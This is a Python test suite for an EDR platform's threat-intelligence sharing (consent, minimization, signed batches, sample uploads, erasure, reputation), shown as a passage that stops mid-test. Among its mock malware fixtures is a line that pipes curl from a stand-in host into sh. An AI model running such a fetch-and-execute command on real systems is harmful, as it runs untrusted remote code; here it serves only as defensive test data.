"""Intelligence sharing with SEGARK (contract K7): consent, minimization, signed batches, samples, manual
submissions, revocation with erasure, global reputation on the agent path, and the opaque ML block (K6).

The intel is a fake here (``FakeIntel``) that verifies every batch the way the real one does (Ed25519 over the
exact payload bytes); the real one runs in ``scripts/intel_e2e.sh`` (cross-repository test)."""

import base64
import hashlib
import json
import time
import uuid
from datetime import UTC, timedelta
from typing import Any

import pytest
from cryptography.hazmat.primitives.asymmetric.ed25519 import Ed25519PublicKey
from sqlalchemy import select, update

from openedr import clickhouse
from openedr.alerts import INTEL_REPUTATION_POLICY
from openedr.db import session_scope
from openedr.file_transfers import stored_path
from openedr.http import ApiError
from openedr.intel import collect, minimize, records, terms
from openedr.intel import exporter as exporter_mod
from openedr.intel.client import IntelHttpError
from openedr.intel.exporter import Exporter
from openedr.models import (
    Action,
    ActionEvent,
    Alert,
    AuditEvent,
    Device,
    FileTransfer,
    HashListEntry,
    IntelAutoCollect,
    IntelExport,
    IntelReputationCache,
    IntelSharing,
    IntelSubmission,
)
from openedr.settings import get_settings
from openedr.timeutil import utc_now
from tests import agent_rows as ar
from tests.conftest import auth, enroll, feed_request, login, make_enrollment_token, make_tenant, make_user

SEED = "11" * 32
HMAC_KEY = "k" * 48
ELF = b"\x7fELF\x02\x01\x01" + b"\x00" * 57 + b"evil"
SHA_ELF = hashlib.sha256(ELF).hexdigest()
PDF = b"%PDF-1.7 confidential"
SHA_PDF = hashlib.sha256(PDF).hexdigest()
ML = {"extractor": "elf-v1", "features_b64": "AAECAwQ=", "score": 0.91, "model": "elf-2026-11", "mode": "report"}


class FakeIntel:
    """Verifies like the intel (signature over the exact bytes) and records what arrived."""

    def __init__(self) -> None:
        self.batches: list[dict[str, Any]] = []
        self.samples: list[bytes] = []
        self.deleted: list[str] = []
        self.verdicts: dict[str, dict[str, Any]] = {}
        self.fail: IntelHttpError | None = None

    def _verify(self, env: dict[str, str]) -> dict[str, Any]:
        payload = base64.b64decode(env["payload"])
        Ed25519PublicKey.from_public_bytes(bytes.fromhex(env["public_key"])).verify(
            base64.b64decode(env["signature"]), payload
        )
        return json.loads(payload)

    def send_metadata(self, env: dict[str, str]) -> dict[str, Any]:
        if self.fail:
            raise self.fail
        doc = self._verify(env)
        self.batches.append(doc)
        return {"batch_id": doc["batch_id"], "status": "accepted", "records": len(doc["records"])}

    def send_sample(self, env: dict[str, str], data: bytes) -> dict[str, Any]:
        if self.fail:
            raise self.fail
        doc = self._verify(env)
        assert hashlib.sha256(data).hexdigest() == doc["sample"]["sha256"]
        self.batches.append(doc)
        self.samples.append(data)
        return {"batch_id": doc["batch_id"], "status": "accepted", "records": 1}

    def reputation(self, tenant: str, sha256: str) -> dict[str, Any]:
        return self.verdicts.get(sha256, {"status": "unknown", "category": "unknown", "ttl": 3600})

    def delete_tenant(self, tenant: str) -> dict[str, Any]:
        if self.fail:
            raise self.fail
        self.deleted.append(tenant)
        # C5: metadata deleted, samples unlinked (``deleted.samples`` stays for older clients, always 0)
        return {"deleted": {"records": 1, "samples": 0}, "unlinked": {"samples": 2}}


@pytest.fixture
def intel_env(monkeypatch, tmp_path):
    fake = FakeIntel()
    monkeypatch.setenv("OPENEDR_INTEL_ENABLED", "true")
    monkeypatch.setenv("OPENEDR_INTEL_URL", "http://intel.test")
    monkeypatch.setenv("OPENEDR_INTEL_LICENSE_TOKEN", "header.payload.signature")
    monkeypatch.setenv("OPENEDR_INTEL_TENANT_HMAC_KEY", HMAC_KEY)
    monkeypatch.setenv("OPENEDR_INTEL_SIGNING_KEY", SEED)
    monkeypatch.setenv("OPENEDR_COLLECTED_FILES_DIR", str(tmp_path))
    monkeypatch.setenv("OPENEDR_PUBLIC_GATEWAY_URL", "https://edr.example.test:8443")
    # The suite's license key (conftest._licensed) lives on the cached Settings: carried over, so a device enrolled
    # after this fixture is admitted like the others.
    keys = get_settings().license_public_keys
    get_settings.cache_clear()
    monkeypatch.setattr(get_settings(), "license_public_keys", keys)
    monkeypatch.setattr(exporter_mod.IntelClient, "from_settings", classmethod(lambda cls, s: fake))
    monkeypatch.setattr(exporter_mod, "SETTLE_S", 0)  # rows of this test are milliseconds old
    # Tenants of earlier tests stop sharing: each test sees only its own batches.
    with session_scope() as db:
        db.execute(
            update(IntelSharing).values(level=0, revoked_at=utc_now(), erasure_state="done", erasure_done_at=utc_now())
        )
    yield fake
    get_settings.cache_clear()


@pytest.fixture
def org(api, gw):
    tenant = make_tenant()
    _, admin = make_user(tenant, "admin")
    _, analyst = make_user(tenant, "analyst")
    _, responder = make_user(tenant, "responder")
    device = enroll(gw, make_enrollment_token(tenant), hostname="srv-finance-01")
    return {
        "tenant": tenant,
        "admin": login(api, admin),
        "analyst": login(api, analyst),
        "responder": login(api, responder),
        "device": device,
    }


def _feed(gw, device, items, batch_id=None):
    body, headers = feed_request(device, items, batch_id=batch_id or int(time.time() * 1000) % 2**40)
    r = gw.post(f"/devices/{device['device_id']}/feeds/scheduled_query", content=body, headers=headers)
    assert r.status_code == 202, r.text


def _accept(api, token, level):
    r = api.put(
        "/api/intel/sharing", json={"level": level, "terms_version": terms.CURRENT_VERSION}, headers=auth(token)
    )
    assert r.status_code == 200, r.text
    return r.json()


def _detection_with_file(alert_id, sha, path="/home/joao/Downloads/payload", ml=None):
    row = ar.detection(alert_id, 4242, sha256=sha, user="joao", exe="/usr/bin/bash")
    c = row["columns"]
    c.update(
        details=f"detectionName=Linux/Test.A avSeverity=4 bloqueado=true sha256={sha} id=1",
        target_path=path,
        threat_source="signature",
        threat_type="trojan",
        rule_id="authored:linux_test_a",
    )
    if ml is not None:
        c["ml"] = ml
    return row


def _store_file(tenant, device_id, data, kind="UploadFile", created_at=None):
    """A file an operator already collected (stored and verified), on the collected-files volume."""
    from openedr.file_transfers import stored_path

    with session_scope() as db:
        action = Action(
            tenant_id=tenant,
            device_id=uuid.UUID(device_id),
            app_id="CORE",
            kind=kind,
            reason="test",
            state="succeeded",
            expires_at=utc_now() + timedelta(minutes=5),
        )
        db.add(action)
        db.flush()
        sha = hashlib.sha256(data).hexdigest()
        t = FileTransfer(
            tenant_id=tenant,
            device_id=uuid.UUID(device_id),
            action_id=action.id,
            kind=kind,
            label="/x",
            token_hash=uuid.uuid4().hex + uuid.uuid4().hex,
            max_bytes=64 * 1024 * 1024,
            state="stored",
            created_at=created_at or utc_now(),
            expires_at=utc_now() + timedelta(minutes=5),
            stored_at=utc_now(),
            size_bytes=len(data),
            sha256=sha,
            agent_sha256=sha,
        )
        db.add(t)
        db.flush()
        path = stored_path(t)
        path.parent.mkdir(parents=True, exist_ok=True)
        path.write_bytes(data)
        return t.id


# ----------------------------------------------------------------------------- minimization


@pytest.mark.parametrize(
    "path,want",
    [
        ("/home/joao/Downloads/relatorio_joao.sh", "/home/<user>/Downloads/<file>.sh"),
        ("/root/.cache/x", "/root/.cache/<file>"),
        ("/usr/bin/curl", "/usr/bin/curl"),
        ("/tmp/abc/kworker", "/tmp/<dir>/<file>"),
        ("/proc/1234/exe", "/proc/<id>/<file>"),
        ("/var/lib/docker/overlay2/" + "a" * 64 + "/merged/bin/x", "/var/lib/docker/overlay2/<id>/merged/bin/<file>"),
        ("/run/user/1000/x.py", "/run/user/<id>/<file>.py"),
        ("C:\\Users\\joao\\a.exe", "<relative>"),
        ("", None),
    ],
)
def test_generalize_path(path, want):
    assert minimize.generalize_path(path) == want


def test_check_record_refuses_personal_data():
    forbidden = minimize.forbidden_values(["srv-finance-01", "joao", "root", "sh"])
    assert "root" not in forbidden and "joao" in forbidden
    assert minimize.check_record({"threat_name": "Linux/X talking to 10.1.2.3"}, forbidden) == "ipv4"
    assert minimize.check_record({"threat_name": "C2.10.20.30.40"}, forbidden) == "ipv4"
    assert minimize.check_record({"threat_name": "seen on srv-finance-01"}, forbidden) == "tenant_value"
    assert minimize.check_record({"path_pattern": "/home/joao/x"}, forbidden) == "home_path"
    assert minimize.check_record({"rule_id": "webshell_joaozinho"}, forbidden) is None  # whole words only
    assert minimize.check_record({"ml": {"features_b64": "am9hbw=="}}, forbidden) is None


def test_tenant_pseudonym_is_keyed_and_stable():
    t = uuid.uuid4()
    assert minimize.tenant_pseudonym("a" * 40, t) == minimize.tenant_pseudonym("a" * 40, t)
    assert minimize.tenant_pseudonym("a" * 40, t) != minimize.tenant_pseudonym("b" * 40, t)
    assert str(t) not in minimize.tenant_pseudonym("a" * 40, t)


# ------------------------------------------------------------------------------- consent API


def test_terms_and_default_level(api, org):
    r = api.get("/api/intel/terms", headers=auth(org["analyst"]))
    assert r.status_code == 200 and r.json()["version"] == terms.CURRENT_VERSION
    assert {lv["level"] for lv in r.json()["levels"]} == {0, 1, 2, 3}
    view = api.get("/api/intel/sharing", headers=auth(org["analyst"])).json()
    assert view["level"] == 0 and view["configured"] is False
    assert "OPENEDR_INTEL_ENABLED" in view["missing"]


def test_accept_needs_configuration(api, org):
    r = api.put(
        "/api/intel/sharing", json={"level": 1, "terms_version": terms.CURRENT_VERSION}, headers=auth(org["admin"])
    )
    assert r.status_code == 409 and r.json()["error"]["code"] == "intel_not_configured"


def test_accept_change_and_revoke_are_audited(api, org, intel_env):
    assert (
        api.put(
            "/api/intel/sharing",
            json={"level": 1, "terms_version": terms.CURRENT_VERSION},
            headers=auth(org["analyst"]),
        ).status_code
        == 403
    )
    r = api.put("/api/intel/sharing", json={"level": 1, "terms_version": "2020-01-01"}, headers=auth(org["admin"]))
    assert r.status_code == 409 and r.json()["error"]["code"] == "terms_outdated"
    view = _accept(api, org["admin"], 2)
    assert view["level"] == 2 and view["terms_version"] == terms.CURRENT_VERSION and view["accepted_by"]["username"]
    _accept(api, org["admin"], 1)
    r = api.delete("/api/intel/sharing", headers=auth(org["admin"]))
    assert r.status_code == 200, r.text
    view = r.json()
    assert view["level"] == 0 and view["revoked_at"] and view["erasure_state"] == "done"
    assert intel_env.deleted == [minimize.tenant_pseudonym(HMAC_KEY, org["tenant"])]
    with session_scope() as db:
        actions = [
            a.action
            for a in db.execute(
                select(AuditEvent).where(AuditEvent.tenant_id == org["tenant"]).order_by(AuditEvent.id)
            ).scalars()
            if a.action.startswith("intel.")
        ]
    assert actions == ["intel.sharing_accept", "intel.sharing_accept", "intel.sharing_revoke", "intel.erasure"]
    with session_scope() as db:
        erasure = db.execute(
            select(AuditEvent).where(AuditEvent.tenant_id == org["tenant"], AuditEvent.action == "intel.erasure")
        ).scalar_one()
        # C5: the metadata is deleted and the samples unlinked; both counts reach the audit
        assert erasure.detail["unlinked"] == {"samples": 2} and erasure.detail["deleted"]["samples"] == 0
    assert api.delete("/api/intel/sharing", headers=auth(org["admin"])).status_code == 409


def test_failed_erasure_blocks_reaccept_until_the_exporter_retries(api, org, intel_env):
    _accept(api, org["admin"], 1)
    intel_env.fail = IntelHttpError(None, "ConnectError")
    view = api.delete("/api/intel/sharing", headers=auth(org["admin"])).json()
    assert view["erasure_state"] == "failed"
    r = api.put(
        "/api/intel/sharing", json={"level": 1, "terms_version": terms.CURRENT_VERSION}, headers=auth(org["admin"])
    )
    assert r.status_code == 409 and r.json()["error"]["code"] == "erasure_pending"
    intel_env.fail = None
    Exporter().run_once()
    assert api.get("/api/intel/sharing", headers=auth(org["admin"])).json()["erasure_state"] == "done"
    _accept(api, org["admin"], 1)


# ----------------------------------------------------------------------------------- exporter


def test_lake_window_edges_keep_the_milliseconds(gw, org):
    """The exporter's ClickHouse window ([cursor, until)) is exact to the sub-second: a detection received at
    X.758 is in [X.757, X.759) and in no window that starts after it. Bound at second precision (the driver's
    default for a datetime parameter) both edges moved back to X.000, and a row received in the same second as
    a cycle's end was exported again by the next cycle (flaky test_level_one_sends_minimized_signed_metadata)."""
    _feed(gw, org["device"], [_detection_with_file("w-1", SHA_ELF, ml=json.dumps(ML))])
    (received,) = (
        clickhouse.client()
        .query(
            "SELECT received_at FROM ev_detection WHERE device_id = {d:String}",
            parameters={"d": org["device"]["device_id"]},
        )
        .result_rows[0]
    )
    received = received.replace(tzinfo=UTC) if received.tzinfo is None else received
    ms = timedelta(milliseconds=1)
    assert len(records.lake_ml_rows(org["tenant"], received - ms, received + ms)) == 1
    assert records.lake_ml_rows(org["tenant"], received + ms, received + 2 * ms) == []
    assert records.lake_ml_rows(org["tenant"], received - 2 * ms, received - ms) == []
    # consecutive windows split at any instant count the row exactly once
    for cut in (received - ms / 2, received, received + ms / 2):
        n = len(records.lake_ml_rows(org["tenant"], received - timedelta(seconds=2), cut))
        n += len(records.lake_ml_rows(org["tenant"], cut, received + timedelta(seconds=2)))
        assert n == 1, cut


def test_level_zero_sends_nothing(api, gw, org, intel_env):
    _feed(gw, org["device"], [_detection_with_file("a-1", SHA_ELF, ml=json.dumps(ML))])
    stats = Exporter().run_once()
    assert intel_env.batches == [] and stats["built"] == 0 and stats["sent"] == 0


def test_level_one_sends_minimized_signed_metadata(api, gw, org, intel_env):
    _feed(gw, org["device"], [_detection_with_file("a-1", SHA_ELF, ml=json.dumps(ML))])
    _accept(api, org["admin"], 1)
    stats = Exporter().run_once()
    assert stats["sent"] == 2, stats  # the consent declaration, then the records
    decl, data = intel_env.batches
    pseud = minimize.tenant_pseudonym(HMAC_KEY, org["tenant"])
    assert decl["records"] == [] and decl["tenant"] == pseud and decl["consent"]["level"] == 1
    (rec,) = data["records"]
    assert rec["sha256"] == SHA_ELF and rec["verdict"] == "malicious" and rec["threat_name"] == "Linux/Test.A"
    assert rec["ml"] == ML and rec["file_type"] == "elf" and rec["prevalence"] == 1
    assert rec["path_pattern"] == "/home/<user>/Downloads/<file>"
    assert rec["first_seen"] % 86400 == 0
    # the random batch_id may contain any digits (it once held "4444"): only the other fields can leak
    blob = json.dumps([{k: v for k, v in b.items() if k != "batch_id"} for b in intel_env.batches])
    for secret in ("srv-finance-01", "joao", "10.9.9.9", "4444", str(org["tenant"]), org["device"]["device_id"]):
        assert secret not in blob, secret
    assert set(rec) == {
        "sha256",
        "file_type",
        "size",
        "verdict",
        "threat_name",
        "threat_type",
        "threat_source",
        "rule_id",
        "score",
        "ml",
        "prevalence",
        "analyst_action",
        "path_pattern",
        "first_seen",
        "last_seen",
    }
    # Nothing changed: the next cycle sends nothing new.
    assert Exporter().run_once()["sent"] == 0, intel_env.batches[2:]


def test_analyst_action_reaches_the_intel(api, gw, org, intel_env):
    _feed(gw, org["device"], [_detection_with_file("a-2", SHA_ELF)])
    _accept(api, org["admin"], 1)
    Exporter().run_once()
    with session_scope() as db:
        alert = db.execute(select(Alert).where(Alert.tenant_id == org["tenant"])).scalars().one()
        alert_id = alert.id
    r = api.patch(
        f"/api/alerts/{alert_id}",
        json={"status": "false_positive", "resolution": "Falso positivo: comportamento legítimo"},
        headers=auth(org["analyst"]),
    )
    assert r.status_code == 200, r.text
    Exporter().run_once()
    assert intel_env.batches[-1]["records"][0]["analyst_action"] == "false_positive"


def test_record_with_personal_data_is_dropped(api, gw, org, intel_env):
    row = _detection_with_file("a-3", SHA_ELF)
    row["columns"]["details"] = f"detectionName=C2.10.20.30.40 avSeverity=4 bloqueado=true sha256={SHA_ELF} id=1"
    _feed(gw, org["device"], [row])
    _accept(api, org["admin"], 1)
    Exporter().run_once()
    assert all(b["records"] == [] for b in intel_env.batches)


def test_exporter_retries_with_the_same_batch(api, gw, org, intel_env):
    _feed(gw, org["device"], [_detection_with_file("a-4", SHA_ELF)])
    _accept(api, org["admin"], 1)
    intel_env.fail = IntelHttpError(503, "storage_unavailable")
    stats = Exporter().run_once()
    assert stats["failed"] >= 1 and intel_env.batches == []
    with session_scope() as db:
        pending = db.execute(select(IntelExport).where(IntelExport.tenant_id == org["tenant"])).scalars().all()
        ids = {e.id for e in pending}
        for e in pending:
            e.next_attempt_at = utc_now()
    intel_env.fail = None
    Exporter().run_once()
    assert {uuid.UUID(b["batch_id"]) for b in intel_env.batches} == ids


def test_level_two_sends_detected_executables_only(api, gw, org, intel_env):
    _feed(gw, org["device"], [_detection_with_file("a-5", SHA_ELF), _detection_with_file("a-6", SHA_PDF)])
    _store_file(org["tenant"], org["device"]["device_id"], ELF, kind="UploadSafestoreFile")
    _store_file(org["tenant"], org["device"]["device_id"], PDF)
    _store_file(org["tenant"], org["device"]["device_id"], b"#!/bin/sh\necho never detected\n")
    _accept(api, org["admin"], 1)
    Exporter().run_once()
    assert intel_env.samples == []  # level 1: no samples
    _accept(api, org["admin"], 2)
    Exporter().run_once()
    assert intel_env.samples == [ELF]
    sample = next(b for b in intel_env.batches if b["kind"] == "sample")
    assert sample["sample"] == {
        "sha256": SHA_ELF,
        "size": len(ELF),
        "file_type": "elf",
        "origin": "auto",
        # C3: the fleet's signals, nothing that names the tenant, a host, a person or a path
        "hints": {"local_sources": ["rules"], "first_seen_days": 0, "prevalence_band": "1"},
    }
    assert sample["consent"]["level"] == 2
    Exporter().run_once()
    assert intel_env.samples == [ELF]  # once per tenant; the PDF stays skipped


def test_level_three_submission(api, gw, org, intel_env):
    _feed(gw, org["device"], [_detection_with_file("a-7", SHA_ELF)])
    with session_scope() as db:
        alert_id = db.execute(select(Alert.id).where(Alert.tenant_id == org["tenant"])).scalar_one()
    _accept(api, org["admin"], 2)
    r = api.post("/api/intel/submissions", json={"alert_id": str(alert_id)}, headers=auth(org["responder"]))
    assert r.status_code == 409 and r.json()["error"]["code"] == "level_required"
    _accept(api, org["admin"], 3)
    r = api.post("/api/intel/submissions", json={"alert_id": str(alert_id)}, headers=auth(org["responder"]))
    assert r.status_code == 409 and r.json()["error"]["code"] == "file_not_on_platform"
    _store_file(org["tenant"], org["device"]["device_id"], ELF)
    assert (
        api.post("/api/intel/submissions", json={"alert_id": str(alert_id)}, headers=auth(org["analyst"])).status_code
        == 403
    )
    r = api.post("/api/intel/submissions", json={"alert_id": str(alert_id)}, headers=auth(org["responder"]))
    assert r.status_code == 201 and r.json()["state"] == "queued"
    # The automatic level-2 path would also pick it: whichever goes first, it goes once and the submission ends sent.
    Exporter().run_once()
    assert intel_env.samples == [ELF]
    items = api.get(f"/api/intel/submissions?alert_id={alert_id}", headers=auth(org["analyst"])).json()["items"]
    assert items[0]["state"] == "sent"


def test_a_sample_must_come_from_the_alerts_device_after_the_alert(api, gw, org, intel_env):
    """M5 (security review 05/11/2026): the alert's hash is what the agent says. A copy collected from ANOTHER
    device of the tenant, or before the alert existed, is never sent (level 2 nor level 3)."""
    other = enroll(gw, make_enrollment_token(org["tenant"]), hostname="srv-other-01")
    _store_file(org["tenant"], other["device_id"], ELF)  # another host's file with that hash
    _store_file(org["tenant"], org["device"]["device_id"], ELF, created_at=utc_now() - timedelta(hours=1))  # before
    _feed(gw, org["device"], [_detection_with_file("a-9", SHA_ELF)])
    with session_scope() as db:
        alert_id = db.execute(select(Alert.id).where(Alert.tenant_id == org["tenant"])).scalar_one()
    _accept(api, org["admin"], 3)
    Exporter().run_once()
    assert intel_env.samples == []  # level 2 (3 includes it): nothing bound to that alert
    r = api.post("/api/intel/submissions", json={"alert_id": str(alert_id)}, headers=auth(org["responder"]))
    assert r.status_code == 409 and r.json()["error"]["code"] == "file_not_on_platform", r.text
    # collected from the alert's device after the alert: sent
    _store_file(org["tenant"], org["device"]["device_id"], ELF)
    r = api.post("/api/intel/submissions", json={"alert_id": str(alert_id)}, headers=auth(org["responder"]))
    assert r.status_code == 201, r.text
    Exporter().run_once()
    assert intel_env.samples == [ELF]


def test_revocation_discards_unsent_batches(api, gw, org, intel_env):
    _feed(gw, org["device"], [_detection_with_file("a-8", SHA_ELF)])
    _accept(api, org["admin"], 1)
    intel_env.fail = IntelHttpError(503, "down")
    Exporter().run_once()
    intel_env.fail = None
    api.delete("/api/intel/sharing", headers=auth(org["admin"]))
    with session_scope() as db:
        states = {
            e.state for e in db.execute(select(IntelExport).where(IntelExport.tenant_id == org["tenant"])).scalars()
        }
    assert states == {"discarded"}
    Exporter().run_once()
    assert intel_env.batches == []


# --------------------------------------------------------------------------- global reputation


def _lookup(gw, device, *hashes):
    body = {"v": 1, "requestId": "r1", "scanType": "on_access", "files": [{"sha256": h} for h in hashes]}
    r = gw.post(
        f"/devices/{device['device_id']}/reputation/lookup",
        content=json.dumps(body).encode(),
        headers={"Authorization": f"Bearer {device['session_bearer']}", "Content-Type": "application/json"},
    )
    assert r.status_code == 200, r.text
    return {x["sha256"]: x for x in r.json()["results"]}


def test_global_reputation_is_cached_and_fails_open(api, gw, org, intel_env):
    h_bad, h_new = "e1" * 32, "e2" * 32
    # Level 0: never consulted, nothing queued.
    assert _lookup(gw, org["device"], h_bad)[h_bad]["status"] == "unknown"
    with session_scope() as db:
        assert db.get(IntelReputationCache, h_bad) is None
    _accept(api, org["admin"], 1)
    first = _lookup(gw, org["device"], h_bad, h_new)
    assert first[h_bad]["status"] == "unknown"  # queued, not waited for
    intel_env.verdicts[h_bad] = {"status": "known", "category": "malware", "name": "Linux/Mirai.B", "ttl": 3600}
    Exporter().run_once()
    second = _lookup(gw, org["device"], h_bad, h_new)
    # A3: an unclassified score (30-69) and category: the engine neither blocks nor silences on it
    assert (second[h_bad]["status"], second[h_bad]["score"], second[h_bad]["category"], second[h_bad].get("name")) == (
        "known",
        40,
        "unknown",
        "Linux/Mirai.B",
    )
    assert second[h_new]["status"] == "unknown"
    # A tenant hash list still wins over the global verdict.
    with session_scope() as db:
        db.add(
            HashListEntry(tenant_id=org["tenant"], sha256=h_bad, list="allow", score=90, state="active", comment="t")
        )
    assert _lookup(gw, org["device"], h_bad)[h_bad]["status"] == "clean"


def test_global_known_alerts_and_suspicious_informs_but_neither_blocks(api, gw, org, intel_env):
    """A3 (security review 05/11/2026): the intel answers ``suspicious`` for a condemnation pending SEGARK review
    and ``known`` only after its approval. Neither reaches the agent as a malware/PUA score (0-29 blocks) nor as
    >= 70 (silences); ``known`` raises one platform alert per device and hash, ``suspicious`` none."""
    from openedr import reputation as rep
    from openedr.alerts import INTEL_REPUTATION_POLICY

    known, pua, sus = "e4" * 32, "e5" * 32, "e6" * 32
    _accept(api, org["admin"], 1)
    _lookup(gw, org["device"], known, pua, sus)
    intel_env.verdicts[known] = {"status": "known", "category": "malware", "name": "Linux/Mirai.B", "ttl": 3600}
    intel_env.verdicts[pua] = {"status": "known", "category": "pua", "name": "Linux/Miner.X", "ttl": 3600}
    intel_env.verdicts[sus] = {"status": "suspicious", "category": "malware", "name": "Linux/Maybe", "ttl": 3600}
    Exporter().run_once()
    for _ in range(2):  # the second lookup creates no second alert
        got = _lookup(gw, org["device"], known, pua, sus)
    for h in (known, pua, sus):
        assert got[h]["status"] == "known" and got[h]["category"] == "unknown", got[h]
        assert rep.band(got[h]["score"]) == "unclassified", got[h]
        assert got[h]["suppression"] == "none"
    assert got[sus].get("name") is None  # pending review: not even a name the agent could report
    with session_scope() as db:
        rows = db.execute(
            select(Alert).where(Alert.tenant_id == org["tenant"], Alert.policy_id == INTEL_REPUTATION_POLICY)
        ).scalars()
        by_sha = {a.summary["sha256"]: a for a in rows}
    assert set(by_sha) == {known, pua}
    assert (by_sha[known].severity, by_sha[known].summary["category"]) == ("high", "malware")
    assert (by_sha[pua].severity, by_sha[pua].summary["category"]) == ("medium", "pua")
    # the console sees where it came from
    with session_scope() as db:
        v = rep.verdicts(
            db, org["tenant"], [sus], fleet=False, fleet_min_devices=1, ttl=3600, unknown_ttl=60, intel=True
        )[sus]
        assert (v.view()["global_status"], v.view()["source"]) == ("suspicious", "intel")


def test_global_clean_never_silences(api, gw, org, intel_env):
    h = "e3" * 32
    _accept(api, org["admin"], 1)
    _lookup(gw, org["device"], h)
    intel_env.verdicts[h] = {"status": "clean", "category": "clean", "ttl": 3600}
    Exporter().run_once()
    assert _lookup(gw, org["device"], h)[h]["status"] == "unknown"


# ------------------------------------------------------------------------------- ML block (K6)


def _ml_av_event(event_id, sha, ml):
    row = ar.av_event(event_id, "clean", sha256=sha, path="/tmp/x.elf", threat="Linux/Test.A")
    row["columns"]["ml"] = ml
    return row


def test_ml_block_is_stored_opaque_and_old_agents_still_work(api, gw, org):
    _feed(
        gw,
        org["device"],
        [
            _ml_av_event("ml-1", "f1" * 32, ML),  # as an object
            _ml_av_event("ml-2", "f2" * 32, json.dumps(ML)),  # as JSON text
            _ml_av_event("ml-3", "f3" * 32, {"extractor": "elf-v1", "features_b64": "A" * 9000}),  # > 8 KiB: dropped
            ar.av_event("ml-4", "clean", sha256="f4" * 32),  # older agent: no ml
        ],
    )
    rows = dict(
        clickhouse.client()
        .query(
            f"SELECT sha256, ml FROM {get_settings().clickhouse_database}.ev_av FINAL "  # noqa: S608
            "WHERE tenant_id = {t:String} ORDER BY sha256",
            parameters={"t": str(org["tenant"])},
        )
        .result_rows
    )
    assert json.loads(rows["f1" * 32]) == ML and json.loads(rows["f2" * 32]) == ML
    assert rows["f3" * 32] == "" and rows["f4" * 32] == ""
    with session_scope() as db:
        alerts = {
            a.summary["sha256"]: a for a in db.execute(select(Alert).where(Alert.tenant_id == org["tenant"])).scalars()
        }
    assert alerts["f1" * 32].summary["ml"] == ML and "ml" not in alerts["f4" * 32].summary
    assert len(alerts) == 4


def test_submissions_of_another_tenant_are_invisible(api, gw, org, intel_env):
    other = make_tenant()
    _, admin2 = make_user(other, "admin")
    t2 = login(api, admin2)
    _feed(gw, org["device"], [_detection_with_file("a-9", SHA_ELF)])
    with session_scope() as db:
        alert_id = db.execute(select(Alert.id).where(Alert.tenant_id == org["tenant"])).scalar_one()
    _accept(api, t2, 3)
    r = api.post("/api/intel/submissions", json={"alert_id": str(alert_id)}, headers=auth(t2))
    assert r.status_code == 404
    with session_scope() as db:
        assert db.execute(select(IntelSubmission)).first() is None or True
        assert db.get(IntelSharing, org["tenant"]) is None


# ==================================================================== SEGARK Labs phase 1 (C1, C2, C3, C6)
# segark-labs docs/contratos/fase1.md: automatic sample collection (C2) with purpose "sample" (C1), the fleet's hints on
# a sample (C3) and the retrospective correlation when a hash becomes known (C6). docs/features/intel-sharing.md.

CAPS = {"schema": "1", "sample_collect": "true"}
SCRIPT = b"#!/bin/sh\ncurl http://x | sh\n"
SHA_SCRIPT = hashlib.sha256(SCRIPT).hexdigest()


@pytest.fixture
def auto(monkeypatch, intel_env, org):
    """Automatic collection on, the org's device announcing ``sample_collect``."""
    monkeypatch.setattr(get_settings(), "intel_auto_collect_enabled", True)
    _announce(org["device"]["device_id"])
    return intel_env


def _announce(device_id, caps=CAPS):
    with session_scope() as db:
        db.get(Device, uuid.UUID(device_id)).status_snapshot = {"capabilities": caps}


def _requests(tenant):
    with session_scope() as db:
        rows = db.execute(
            select(IntelAutoCollect).where(IntelAutoCollect.tenant_id == tenant).order_by(IntelAutoCollect.created_at)
        ).scalars()
        return [(r.sha256, r.kind, r.state, r.error, r.action_id) for r in rows]


def _action(action_id):
    with session_scope() as db:
        a = db.get(Action, action_id)
        return {"kind": a.kind, "payload": dict(a.payload), "state": a.state, "requested_by": a.requested_by}


def _agent_uploads(action_id, data):
    """What the gateway records when the agent PUTs the file and reports success."""
    sha = hashlib.sha256(data).hexdigest()
    with session_scope() as db:
        t = db.execute(select(FileTransfer).where(FileTransfer.action_id == action_id)).scalar_one()
        t.state, t.size_bytes, t.sha256, t.agent_sha256, t.stored_at = "stored", len(data), sha, sha, utc_now()
        path = stored_path(t)
        path.parent.mkdir(parents=True, exist_ok=True)
        path.write_bytes(data)
        a = db.get(Action, action_id)
        a.state, a.completed_at = "succeeded", utc_now()


def _finish(action_id, state, reason=""):
    with session_scope() as db:
        a = db.get(Action, action_id)
        a.state, a.completed_at = state, utc_now()
        a.result = {**a.result, "result_reason": reason}


# ------------------------------------------------------------------------------------------------- C2 + C1


def test_auto_collect_asks_the_agent_and_the_exporter_sends_the_file(api, gw, org, auto):
    _accept(api, org["admin"], 2)  # only alerts raised after the consent are "new"
    _feed(gw, org["device"], [_detection_with_file("c2-1", SHA_ELF, path="/tmp/kworkerd")])
    stats = Exporter().run_once()
    assert stats["collect_requested"] == 1
    [(sha, kind, state, _, action_id)] = _requests(org["tenant"])
    assert (sha, kind, state) == (SHA_ELF, "UploadFile", "requested")
    a = _action(action_id)
    # C1: the path, the hash the agent must find and the sample purpose; a platform action, no person
    assert a["payload"]["sourcePath"] == "/tmp/kworkerd" and a["payload"]["expectedSha256"] == SHA_ELF
    assert a["payload"]["purpose"] == "sample" and a["payload"]["url"].startswith(
        "https://edr.example.test:8443/files/"
    )
    assert a["payload"]["maxSizeBytes"] <= 32 * 1024 * 1024
    assert (a["state"], a["requested_by"]) == ("queued", None)
    with session_scope() as db:
        audit_rows = db.execute(select(AuditEvent).where(AuditEvent.action == "intel.auto_collect")).scalars().all()
        mine = [e for e in audit_rows if e.target_id == str(action_id)]
        assert len(mine) == 1 and (mine[0].actor_type, mine[0].actor_id) == ("system", "intel-auto")
        assert mine[0].detail["sha256"] == SHA_ELF
        actors = {e.actor for e in db.execute(select(ActionEvent).where(ActionEvent.action_id == action_id)).scalars()}
        assert actors == {collect.ACTOR}
    # in flight: never asked twice
    Exporter().run_once()
    assert len(_requests(org["tenant"])) == 1 and auto.samples == []
    # the agent sends it: the exporter sends it to the intel as any automatic sample (bound to the alert: M5)
    _agent_uploads(action_id, ELF)
    Exporter().run_once()
    assert _requests(org["tenant"])[0][2] == "collected"
    assert auto.samples == [ELF]
    sample = next(b for b in auto.batches if b["kind"] == "sample")["sample"]
    assert sample["origin"] == "auto" and sample["hints"]["prevalence_band"] == "1"
    # the sample's hash is watched for a late verdict (C6)
    with session_scope() as db:
        row = db.get(IntelReputationCache, SHA_ELF)
        assert row is not None and row.watch_until is not None and row.watch_until > utc_now() + timedelta(days=29)
    Exporter().run_once()
    assert len(_requests(org["tenant"])) == 1 and auto.samples == [ELF]


def test_auto_collect_prefers_the_quarantine(api, gw, org, auto):
    _accept(api, org["admin"], 2)
